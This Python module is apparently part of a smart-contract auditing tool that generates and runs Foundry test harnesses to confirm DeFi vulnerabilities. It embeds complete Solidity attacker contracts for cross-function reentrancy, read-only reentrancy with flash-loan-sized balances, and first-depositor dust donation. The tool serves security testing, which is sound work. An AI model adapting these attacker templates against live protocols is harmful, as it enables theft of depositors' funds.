"""Stage 18.2: executable DeFi attack playbooks.

Each harness is a complete Foundry test source built either on top of a
harvested fixture or on a standalone deployment. The generated tests use only
real calls against the target; no `assertTrue(true)` placeholders are emitted.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Iterable

from vuln_forge.core.invariant_engine import (
    _constructor_call,
    _normalize_surface,
    _relative_import,
    _select_contract,
    _target_pragma,
)
from vuln_forge.core.test_harvester import (
    FixtureMatch,
    fixture_token_variable,
    render_shell,
)

DEFAULT_FLASHLOAN = "1000 ether"
DUST = "1"


@dataclass
class DefiHarness:
    id: str
    kind: str
    title: str
    attack_class: str
    contract_name: str
    target_contract: str
    functions: list[str]
    source: str
    expectation: str = "pass"

    def to_dict(self) -> dict[str, Any]:
        return {
            "id": self.id,
            "kind": self.kind,
            "title": self.title,
            "attack_class": self.attack_class,
            "contract_name": self.contract_name,
            "target_contract": self.target_contract,
            "functions": self.functions,
            "expectation": self.expectation,
        }


def _defi_target(report: dict[str, Any], contract: str = "") -> dict[str, Any] | None:
    target = _select_contract(report, contract)
    if contract or target is None:
        return target
    candidates = []
    for item in report.get("contracts", []) or []:
        names = {
            str(entry.get("function") or "")
            for entry in item.get("entry_points", []) or []
        }
        if {"deposit", "withdraw"}.issubset(names):
            candidates.append(item)
    if not candidates:
        return target
    return max(
        candidates,
        key=lambda item: (
            len(item.get("entry_points", []) or []),
            len(item.get("state_variables", []) or []),
        ),
    )


def _shell(
    project_root: Path,
    surface: dict[str, Any],
    contract: str,
    fixture: FixtureMatch | None,
) -> dict[str, Any] | None:
    report = _normalize_surface(surface)
    target = _defi_target(report, contract)
    if target is None:
        return None
    target_file = str(target.get("file") or "")
    test_dir = project_root / "test" / "centurion"
    pragma = _target_pragma(project_root, target_file, "^0.8.20")
    if fixture is not None:
        harvested = render_shell(fixture, test_dir, fallback_pragma=pragma)
        return {
            "target": target,
            "pragma": harvested.pragma,
            "base": harvested.base_contract,
            "target_ref": harvested.target_variable,
            "setup": harvested.set_up_override,
            "imports": [f'import {{{harvested.base_contract}}} from "{harvested.import_path}";'],
            "mode": "harvested",
            "fixture": fixture,
            "root": project_root,
        }
    constructor = _constructor_call(project_root, target)
    if constructor is None:
        return None
    contract_name = str(target.get("name") or "")
    import_path = _relative_import(project_root, target_file, test_dir)
    return {
        "target": target,
        "pragma": pragma,
        "base": "Test",
        "target_ref": "target",
        "setup": (
            f"    {contract_name} internal target;\n\n"
            "    function setUp() public {\n"
            f"        target = {constructor};\n"
            "    }\n"
        ),
        "imports": [f'import {{{contract_name}}} from "{import_path}";'],
        "mode": "standalone",
        "fixture": fixture,
        "root": project_root,
    }


def _clean_param(part: str) -> str:
    tokens = part.strip().split()
    if not tokens:
        return ""
    if len(tokens) == 1:
        return tokens[0]
    if tokens[-1] in {"memory", "calldata", "storage", "payable"}:
        return " ".join(tokens)
    return " ".join(tokens[:-1])


def _source_entries(
    project_root: Path | None, contract: dict[str, Any]
) -> dict[str, str]:
    if project_root is None:
        return {}
    file_name = str(contract.get("file") or "")
    if not file_name:
        return {}
    path = Path(file_name)
    if not path.is_absolute():
        path = project_root / path
    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return {}
    result: dict[str, str] = {}
    for match in re.finditer(
        r"\bfunction\s+([A-Za-z_]\w*)\s*\(([^)]*)\)([^;{]*)", text, re.DOTALL
    ):
        name = match.group(1)
        tail = match.group(3)
        if "internal" in tail or "private" in tail:
            continue
        types = []
        for part in re.split(r",(?![^()]*\))", match.group(2)):
            part = part.strip()
            if not part:
                continue
            cleaned = _clean_param(part)
            for word in ("memory", "calldata", "storage", "payable"):
                cleaned = cleaned.replace(word, "")
            types.append(" ".join(cleaned.split()))
        result.setdefault(name, f"{name}({','.join(types)})")
    return result


def _entry_map(
    contract: dict[str, Any], project_root: Path | None = None
) -> dict[str, str]:
    result = {}
    for entry in contract.get("entry_points", []) or []:
        name = str(entry.get("function") or "")
        if name:
            result[name] = str(entry.get("signature") or "")
    for variable in contract.get("state_variables", []) or []:
        for key in ("readers", "writers"):
            for item in variable.get(key, []) or []:
                name = str(item.get("function") or "")
                if name:
                    result.setdefault(name, str(item.get("signature") or ""))
    for name, signature in _source_entries(project_root, contract).items():
        result.setdefault(name, signature)
    return result


def _erc20_deposit_signature(entries: dict[str, str]) -> str:
    for signature in ("deposit(uint256)", "deposit(uint256,address)"):
        if entries.get("deposit") == signature:
            return signature
    return ""


def _erc20_withdraw_signature(entries: dict[str, str]) -> str:
    for signature in (
        "withdraw(uint256)",
        "withdraw(uint256,address,address)",
    ):
        if entries.get("withdraw") == signature:
            return signature
    return ""


def _token_expression(shell: dict[str, Any]) -> str:
    target = shell["target_ref"]
    entries = _entry_map(shell["target"], shell.get("root"))
    for getter in ("asset", "token", "underlying"):
        if entries.get(getter) == f"{getter}()":
            return f"{target}.{getter}()"
    fixture = shell.get("fixture")
    if fixture is not None:
        token = fixture_token_variable(fixture)
        if token:
            return token
    return ""


def _price_expression(entries: dict[str, str]) -> str:
    for name in ("getSharePrice", "price", "getPrice", "totalAssets"):
        if entries.get(name) == f"{name}()":
            return f"{name}()"
    for name in ("convertToAssets", "previewRedeem", "convertToShares"):
        if entries.get(name) == f"{name}(uint256)":
            return f"{name}(1e18)"
    return ""


def _centurion_deal_helper(constants: str) -> str:
    return constants + """
    function _centurionDeal(address token, address to, uint256 amount) internal {
        (bool ok,) = token.call(
            abi.encodeWithSignature("mint(address,uint256)", to, amount)
        );
        if (!ok) {
            CenturionVmStore(address(vm)).store(
                token,
                keccak256(abi.encode(to, uint256(0))),
                bytes32(amount)
            );
        }
    }
"""


def _erc20_helpers() -> str:
    return """interface CenturionVmStore {
    function store(address target, bytes32 slot, bytes32 value) external;
}

interface CenturionIERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount)
        external
        returns (bool);
}
"""


def _base_contract(
    shell: dict[str, Any],
    contract_name: str,
    constants: str,
    setup: str,
    functions: str,
    helper_contracts: str = "",
) -> str:
    return f"""// SPDX-License-Identifier: MIT
pragma solidity {shell['pragma']};

import {{Test}} from "forge-std/Test.sol";
{chr(10).join(shell['imports'])}

{helper_contracts}

contract {contract_name} is {shell['base']} {{
    address internal constant CENTURION_ATTACKER = address(0xBEEF);
    address internal constant CENTURION_VICTIM = address(0xCAFE);
    address internal constant CENTURION_ACCOMPLICE = address(0xBAD);
{constants}
{shell['setup']}{setup}
{functions}
}}
"""


def build_cross_function_harness(
    project_root: str | Path,
    surface: dict[str, Any],
    fixture: FixtureMatch | None = None,
    contract: str = "",
) -> DefiHarness | None:
    root = Path(project_root).resolve()
    shell = _shell(root, surface, contract, fixture)
    if shell is None:
        return None
    entries = _entry_map(shell["target"], shell.get("root"))
    if not {"deposit", "withdraw", "transfer"}.issubset(entries):
        return None
    if "deposit()" not in entries.get("deposit", "") or "withdraw()" not in entries.get("withdraw", ""):
        return None
    if "transfer(address,uint256)" not in entries.get("transfer", ""):
        return None
    target = shell["target_ref"]
    target_type = str(shell["target"].get("name") or "")
    helper = f"""contract CenturionCrossFunctionAttacker {{
    address public target;
    address public accomplice;
    uint256 public amount;
    bool private entered;

    constructor(address target_, address accomplice_, uint256 amount_) {{
        target = target_;
        accomplice = accomplice_;
        amount = amount_;
    }}

    receive() external payable {{ _reenter(); }}
    fallback() external payable {{ _reenter(); }}

    function deposit() external payable {{
        (bool ok,) = target.call{{value: msg.value}}(abi.encodeWithSignature("deposit()"));
        require(ok, "deposit failed");
    }}

    function attack() external {{
        (bool ok,) = target.call(abi.encodeWithSignature("withdraw()"));
        require(ok, "withdraw failed");
    }}

    function _reenter() internal {{
        if (entered) return;
        entered = true;
        (bool ok,) = target.call(
            abi.encodeWithSignature("transfer(address,uint256)", accomplice, amount)
        );
        require(ok, "cross-function transfer failed");
    }}
}}"""
    functions = f"""
    function test_centurion_cross_function_reentrancy() public {{
        CenturionCrossFunctionAttacker attacker =
            new CenturionCrossFunctionAttacker(address({target}), CENTURION_ACCOMPLICE, 1 ether);
        vm.deal(address(attacker), 1 ether);
        attacker.deposit{{value: 1 ether}}();

        vm.deal(CENTURION_VICTIM, 1 ether);
        vm.prank(CENTURION_VICTIM);
        {target}.deposit{{value: 1 ether}}();

        attacker.attack();
        vm.prank(CENTURION_ACCOMPLICE);
        {target}.withdraw();

        assertGt(
            {target}.shares(CENTURION_VICTIM),
            address({target}).balance,
            "victim shares are unbacked after cross-function reentrancy"
        );
    }}
"""
    source = _base_contract(
        shell,
        "CenturionCrossFunctionHarness",
        "",
        "",
        functions,
        helper,
    )
    return DefiHarness(
        id="cross-function-reentrancy",
        kind="cross_function_reentrancy",
        title="Cross-function reentrancy through a second state writer",
        attack_class="callback_bypass",
        contract_name="CenturionCrossFunctionHarness",
        target_contract=target_type,
        functions=["deposit", "withdraw", "transfer"],
        source=source,
    )


def _price_expression(entries: dict[str, str]) -> tuple[str, str]:
    for name in ("getSharePrice", "price", "getPrice", "totalAssets"):
        if entries.get(name) == f"{name}()":
            return f"{name}()", f"{name}()"
    for name in ("convertToAssets", "previewRedeem", "convertToShares"):
        if entries.get(name) == f"{name}(uint256)":
            return f"{name}(uint256)", f"{name}(1e18)"
    return "", ""


def _defi_shares_getter(entries: dict[str, str]) -> str:
    for name in ("shares", "balanceOf", "sharesOf"):
        if entries.get(name) == f"{name}(address)":
            return name
    return ""


def _entry_call(
    name: str, signature: str, amount: str, receiver: str = "address(this)"
) -> str:
    if signature == f"{name}(uint256,address)":
        return f'abi.encodeWithSignature("{signature}", {amount}, {receiver})'
    if signature == f"{name}(uint256,address,address)":
        return (
            f'abi.encodeWithSignature("{signature}", {amount}, '
            f"{receiver}, {receiver})"
        )
    return f'abi.encodeWithSignature("{signature}", {amount})'


def build_read_only_harness(
    project_root: str | Path,
    surface: dict[str, Any],
    fixture: FixtureMatch | None = None,
    contract: str = "",
    large_balance: bool = False,
) -> DefiHarness | None:
    root = Path(project_root).resolve()
    shell = _shell(root, surface, contract, fixture)
    if shell is None:
        return None
    entries = _entry_map(shell["target"], shell.get("root"))
    price_signature, price_call = _price_expression(entries)
    if not price_call:
        return None
    target = shell["target_ref"]
    target_type = str(shell["target"].get("name") or "")
    amount = DEFAULT_FLASHLOAN if large_balance else "1 ether"
    eth = "deposit()" in entries.get("deposit", "") and "withdraw(uint256)" in entries.get(
        "withdraw", ""
    )
    erc20_deposit = _erc20_deposit_signature(entries)
    erc20_withdraw = _erc20_withdraw_signature(entries)
    erc20 = bool(erc20_deposit and erc20_withdraw)
    token = _token_expression(shell) if erc20 else ""
    if not eth and not erc20:
        return None
    if erc20 and not token:
        return None
    constants = ""
    helper_contracts = ""
    test_name = "test_centurion_flashloan_read_only" if large_balance else "test_centurion_read_only_reentrancy"
    if eth:
        helper = f"""contract CenturionReadOnlyAttacker {{
    address public target;
    uint256 public priceDuring;
    bool private entered;

    constructor(address target_) {{
        target = target_;
    }}

    receive() external payable {{ _capture(); }}
    fallback() external payable {{ _capture(); }}

    function deposit() external payable {{
        (bool ok,) = target.call{{value: msg.value}}(abi.encodeWithSignature("deposit()"));
        require(ok, "deposit failed");
    }}

    function attack(uint256 amount) external {{
        (bool ok,) = target.call(abi.encodeWithSignature("withdraw(uint256)", amount));
        require(ok, "withdraw failed");
    }}

    function _capture() internal {{
        if (entered) return;
        entered = true;
        (bool ok, bytes memory data) = target.staticcall(
            abi.encodeWithSignature("{price_signature}")
        );
        if (ok && data.length >= 32) {{
            priceDuring = abi.decode(data, (uint256));
        }}
    }}
}}"""
        functions = f"""
    function {test_name}() public {{
        CenturionReadOnlyAttacker attacker =
            new CenturionReadOnlyAttacker(address({target}));
        vm.deal(address(attacker), {amount});
        attacker.deposit{{value: {amount}}}();

        vm.deal(CENTURION_VICTIM, 1 ether);
        vm.prank(CENTURION_VICTIM);
        {target}.deposit{{value: 1 ether}}();

        uint256 priceBefore = {target}.{price_call};
        attacker.attack(1 ether);
        require(attacker.priceDuring() != 0, "callback did not fire");
        // Ignore one-wei integer rounding in a consistent implementation.
        assertLt(
            attacker.priceDuring() + priceBefore / 1000,
            priceBefore,
            "read-only price anomaly during callback"
        );
    }}
"""
    else:
        deposit_payload = _entry_call("deposit", erc20_deposit, "amount")
        withdraw_payload = _entry_call("withdraw", erc20_withdraw, "amount")
        victim_deposit = _entry_call(
            "deposit", erc20_deposit, "victimAmount", "CENTURION_VICTIM"
        )
        constants = _centurion_deal_helper(constants)
        helper_contracts = _erc20_helpers()
        helper = f"""contract CenturionReadOnlyAttacker {{
    address public target;
    address public token;
    uint256 public priceDuring;
    bool private entered;

    constructor(address target_, address token_) {{
        target = target_;
        token = token_;
        CenturionIERC20(token_).approve(target_, type(uint256).max);
    }}

    receive() external payable {{ _capture(); }}
    fallback() external payable {{ _capture(); }}

    function onTokenTransfer() external {{ _capture(); }}

    function deposit(uint256 amount) external {{
        (bool ok,) = target.call({deposit_payload});
        require(ok, "deposit failed");
    }}

    function attack(uint256 amount) external {{
        (bool ok,) = target.call({withdraw_payload});
        require(ok, "withdraw failed");
    }}

    function _capture() internal {{
        if (entered) return;
        entered = true;
        (bool ok, bytes memory data) = target.staticcall(
            abi.encodeWithSignature("{price_signature}")
        );
        if (ok && data.length >= 32) {{
            priceDuring = abi.decode(data, (uint256));
        }}
    }}
}}"""
        functions = f"""
    function {test_name}() public {{
        address tokenAddress = address({token});
        CenturionReadOnlyAttacker attacker =
            new CenturionReadOnlyAttacker(address({target}), tokenAddress);
        _centurionDeal(tokenAddress, address(attacker), {amount});
        attacker.deposit({amount});

        uint256 victimAmount = 1 ether;
        _centurionDeal(tokenAddress, CENTURION_VICTIM, victimAmount);
        vm.prank(CENTURION_VICTIM);
        CenturionIERC20(tokenAddress).approve(address({target}), victimAmount);
        vm.prank(CENTURION_VICTIM);
        (bool victimOk,) = address({target}).call({victim_deposit});
        require(victimOk, "victim deposit failed");

        uint256 priceBefore = {target}.{price_call};
        attacker.attack({amount});
        require(attacker.priceDuring() != 0, "callback did not fire");
        // Ignore one-wei integer rounding in a consistent implementation.
        assertLt(
            attacker.priceDuring() + priceBefore / 1000,
            priceBefore,
            "read-only price anomaly during callback"
        );
    }}
"""
    contract_name = (
        "CenturionFlashloanHarness" if large_balance else "CenturionReadOnlyHarness"
    )
    source = _base_contract(
        shell,
        contract_name,
        constants,
        "",
        functions,
        helper + "\n\n" + helper_contracts,
    )
    kind = "flashloan_read_only" if large_balance else "read_only_reentrancy"
    return DefiHarness(
        id=kind.replace("_", "-"),
        kind=kind,
        title="Read-only reentrancy against a price/share getter",
        attack_class="read_only_reentrancy",
        contract_name=contract_name,
        target_contract=target_type,
        functions=["deposit", "withdraw", price_call],
        source=source,
    )


def build_dust_harness(
    project_root: str | Path,
    surface: dict[str, Any],
    fixture: FixtureMatch | None = None,
    contract: str = "",
) -> DefiHarness | None:
    root = Path(project_root).resolve()
    shell = _shell(root, surface, contract, fixture)
    if shell is None:
        return None
    entries = _entry_map(shell["target"], shell.get("root"))
    target = shell["target_ref"]
    target_type = str(shell["target"].get("name") or "")
    eth = "deposit()" in entries.get("deposit", "") and "withdraw(uint256)" in entries.get(
        "withdraw", ""
    )
    erc20_deposit = _erc20_deposit_signature(entries)
    erc20_withdraw = _erc20_withdraw_signature(entries)
    erc20 = bool(erc20_deposit and erc20_withdraw)
    token = _token_expression(shell) if erc20 else ""
    if not eth and not erc20:
        return None
    if erc20 and not token:
        return None
    if eth:
        functions = f"""
    function test_centurion_first_depositor_dust_donation() public {{
        vm.deal(CENTURION_VICTIM, 1 ether);
        vm.prank(CENTURION_VICTIM);
        {target}.deposit{{value: 1 ether}}();
        uint256 sharesBefore = {target}.shares(CENTURION_VICTIM);

        // Direct 1 wei donation changes totalAssets without minting shares.
        vm.deal(address({target}), address({target}).balance + 1);
        vm.prank(CENTURION_VICTIM);
        {target}.withdraw(1);

        uint256 sharesAfter = {target}.shares(CENTURION_VICTIM);
        assertGe(
            sharesAfter,
            sharesBefore,
            "dust withdrawal burned victim shares"
        );
    }}
"""
        source = _base_contract(shell, "CenturionDustHarness", "", "", functions)
    else:
        getter = _defi_shares_getter(entries)
        if not getter:
            return None
        deposit_payload = _entry_call(
            "deposit", erc20_deposit, "amount", "CENTURION_VICTIM"
        )
        withdraw_payload = _entry_call(
            "withdraw", erc20_withdraw, "1", "CENTURION_VICTIM"
        )
        constants = _centurion_deal_helper("")
        helper_contracts = _erc20_helpers()
        functions = f"""
    function test_centurion_first_depositor_dust_donation() public {{
        address tokenAddress = address({token});
        uint256 amount = 1 ether;
        _centurionDeal(tokenAddress, CENTURION_VICTIM, amount);
        vm.prank(CENTURION_VICTIM);
        CenturionIERC20(tokenAddress).approve(address({target}), amount);
        vm.prank(CENTURION_VICTIM);
        (bool depositOk,) = address({target}).call({deposit_payload});
        require(depositOk, "victim deposit failed");
        uint256 sharesBefore = {target}.{getter}(CENTURION_VICTIM);

        // Direct 1 unit donation changes totalAssets without minting shares.
        _centurionDeal(
            tokenAddress,
            address({target}),
            CenturionIERC20(tokenAddress).balanceOf(address({target})) + 1
        );
        vm.prank(CENTURION_VICTIM);
        (bool withdrawOk,) = address({target}).call({withdraw_payload});
        require(withdrawOk, "victim withdraw failed");

        uint256 sharesAfter = {target}.{getter}(CENTURION_VICTIM);
        assertGe(
            sharesAfter,
            sharesBefore,
            "dust withdrawal burned victim shares"
        );
    }}
"""
        source = _base_contract(
            shell,
            "CenturionDustHarness",
            constants,
            "",
            functions,
            helper_contracts,
        )
    return DefiHarness(
        id="first-depositor-dust",
        kind="dust_donation",
        title="First-depositor dust donation and withdrawal",
        attack_class="rounding_drain",
        contract_name="CenturionDustHarness",
        target_contract=target_type,
        functions=["deposit", "withdraw"],
        source=source,
    )


def build_defi_harnesses(
    project_root: str | Path,
    surface: dict[str, Any],
    classification: dict[str, Any] | None = None,
    fixture: FixtureMatch | None = None,
    contract: str = "",
    include_flashloan: bool = True,
    include_dust: bool = False,
) -> list[DefiHarness]:
    """Build all supported playbooks for the selected target."""
    harnesses: list[DefiHarness] = []
    cross = build_cross_function_harness(project_root, surface, fixture, contract)
    if cross:
        harnesses.append(cross)
    read_only = build_read_only_harness(project_root, surface, fixture, contract)
    if read_only:
        harnesses.append(read_only)
        if include_flashloan:
            flashloan = build_read_only_harness(
                project_root, surface, fixture, contract, large_balance=True
            )
            if flashloan:
                harnesses.append(flashloan)
    if include_dust:
        dust = build_dust_harness(project_root, surface, fixture, contract)
        if dust:
            harnesses.append(dust)
    return harnesses


def run_defi_harnesses(
    project_root: str | Path,
    surface: dict[str, Any],
    classification: dict[str, Any] | None = None,
    fixtures: Iterable[Any] | None = None,
    contract: str = "",
    forge_runner: Any | None = None,
    out_dir: str | Path | None = None,
    include_flashloan: bool = True,
    include_dust: bool = False,
) -> dict[str, Any]:
    """Execute all generated DeFi playbooks and return confirmed/refuted results."""
    from vuln_forge.core.execution import ForgeExecutor
    from vuln_forge.core.test_harvester import match_fixture

    root = Path(project_root).resolve()
    target = _defi_target(_normalize_surface(surface), contract)
    if target is None:
        return {"status": "skipped", "reason": "no attack-surface contract", "harnesses": []}
    fixture = match_fixture(
        list(fixtures or []),
        str(target.get("name") or ""),
        str(target.get("file") or ""),
        purpose="adapter",
    )
    harnesses = build_defi_harnesses(
        root,
        surface,
        classification,
        fixture,
        contract,
        include_flashloan=include_flashloan,
        include_dust=include_dust,
    )
    if not harnesses:
        return {"status": "skipped", "reason": "no supported DeFi playbook", "harnesses": []}
    forge = forge_runner or ForgeExecutor(root)
    output = Path(out_dir) if out_dir else root / "centurion_output" / "defi"
    output.mkdir(parents=True, exist_ok=True)
    results = []
    confirmed = 0
    refuted = 0
    for harness in harnesses:
        result = forge.run_test_filtered(
            harness.source,
            harness.contract_name,
            match_contract=harness.contract_name,
            match_test="test_centurion_",
        )
        status = str(result.get("status") or "unknown")
        record = {
            **harness.to_dict(),
            "status": "confirmed" if status == "passed" else "refuted" if status == "failed" else status,
            "trace": str(result.get("trace") or "")[-8000:],
            "returncode": result.get("returncode"),
            "source": harness.source,
        }
        if status == "passed":
            confirmed += 1
            (output / f"{harness.contract_name}.t.sol").write_text(
                harness.source, encoding="utf-8"
            )
        elif status == "failed":
            refuted += 1
        results.append(record)
    payload = {
        "status": "complete",
        "runner": "forge-defi-harnesses",
        "confirmed": confirmed,
        "refuted": refuted,
        "harnesses": results,
    }
    (output / "defi_result.json").write_text(
        json.dumps(payload, indent=2, ensure_ascii=False),
        encoding="utf-8",
    )
    return payload
